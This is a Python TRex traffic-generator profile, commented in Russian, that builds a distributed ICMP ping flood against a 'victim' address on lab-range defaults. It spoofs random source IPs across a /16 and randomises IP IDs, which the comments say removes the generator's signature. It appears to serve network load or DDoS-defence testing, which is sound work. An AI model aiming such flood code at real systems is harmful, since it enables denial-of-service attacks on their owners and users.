from trex_stl_lib.api import *
import random

class STLI1(object):
    """
    Профиль для генерации распределенного ICMP Flood (Ping Flood).
    """
    def __init__(self):
        # Базовый рейт отправки пакетов (PPS), может быть переопределен раннером при помощи мультипликатора
        self.total_pps_base = 1000

    def get_streams(self, direction=0, **kwargs):
        # Трафик должен генерироваться только из порта 0 (Trex Client)
        if direction == 1:
            return []

        # Динамические адреса передаем при запуске из раннера с фоллбэком на дефолт
        # target_ip - IP-адрес жертвы
        target_ip    = kwargs.get("dst_ip", "10.0.70.2") 
        # Диапазон IP-адресов источника для спуфинга
        src_ip_start = kwargs.get("src_ip_start", "15.0.0.1")
        src_ip_end   = kwargs.get("src_ip_end", "15.0.255.254")

        # MAC-адреса для L2 уровня (если переданы)
        dst_mac = kwargs.get("dst_mac")
        src_mac = kwargs.get("src_mac")
        eth = Ether(src=src_mac, dst=dst_mac) if dst_mac and src_mac else Ether() 

        # Payload ping-запроса (32 байта)
        payload = b"abcdefghijklmnopqrstuvwabcdefghi" 

        streams = []
        # Создаем пул из 64 потоков для создания энтропии в ICMP заголовках
        # Это нужно, чтобы обойти ограничения TRex на динамическое изменение ICMP чексуммы в VM
        num_streams = 64
        stream_pps = self.total_pps_base / num_streams

        for i in range(num_streams):
            # Рандомизируем ICMP на этапе Scapy.
            icmp_id = random.randint(1, 65535)
            icmp_seq = random.randint(1, 65535)

            # Формируем базовый пакет: L2 / IPv4 / ICMP Echo Request / Payload
            pkt = eth / IP(src=src_ip_start, dst=target_ip) / ICMP(type=8, code=0, id=icmp_id, seq=icmp_seq) / payload

            # Включаем VM, которая меняет ТОЛЬКО IP-слой.
            vm = STLScVmRaw([
                # Рандомный перебор Source IP
                # Подменяет IP-адрес отправителя на случайный из заданного диапазона
                STLVmFlowVar(name="src_ip", min_value=src_ip_start, max_value=src_ip_end, size=4, op="random"),
                STLVmWrFlowVar(fv_name="src_ip", pkt_offset="IP.src"),

                # Рандомизация IP.id 
                # Убирает сигнатуру генератора (статичный IP ID)
                STLVmFlowVar(name="ip_id", min_value=1, max_value=65535, size=2, op="random"),
                STLVmWrFlowVar(fv_name="ip_id", pkt_offset="IP.id"),

                # Пересчитываем только чексумму IPv4
                # Чексумму ICMP не пересчитываем, так как ее тело не меняется на лету
                STLVmFixIpv4(offset="IP")
            ])

            streams.append(
                STLStream(
                    name="icmp_flood_{}".format(i),
                    packet=STLPktBuilder(pkt=pkt, vm=vm),
                    mode=STLTXCont(pps=stream_pps)
                )
            )

        return streams

def register():
    # Регистрация профиля в TRex
    return STLI1()